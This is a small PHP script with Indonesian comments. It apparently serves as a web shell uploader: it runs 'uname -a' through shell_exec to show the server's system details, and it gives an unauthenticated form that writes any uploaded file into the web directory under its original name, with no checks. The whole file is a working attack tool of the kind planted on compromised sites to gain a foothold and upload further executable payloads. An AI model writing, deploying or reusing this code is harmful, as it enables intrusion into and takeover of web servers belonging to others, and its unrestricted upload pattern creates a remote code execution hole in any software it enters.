<?php
echo "<h3>System Info:</h3>";
// Menjalankan perintah uname -a dan menampilkan hasilnya
echo "<pre>" . shell_exec('uname -a') . "</pre>";
echo "<hr>";

if(isset($_FILES['f'])) {
    // Mengambil nama file asli
    $name = $_FILES['f']['name'];
    // Memindahkan file dari temp ke direktori saat ini
    if(move_uploaded_file($_FILES['f']['tmp_name'], $name)) {
        echo "<font color='green'>Upload Sukses: $name</font><br><br>";
    } else {
        echo "<font color='red'>Upload Gagal!</font><br><br>";
    }
}
?>

<form method="POST" enctype="multipart/form-data">
    <input type="file" name="f">
    <input type="submit" value="Upload">
</form>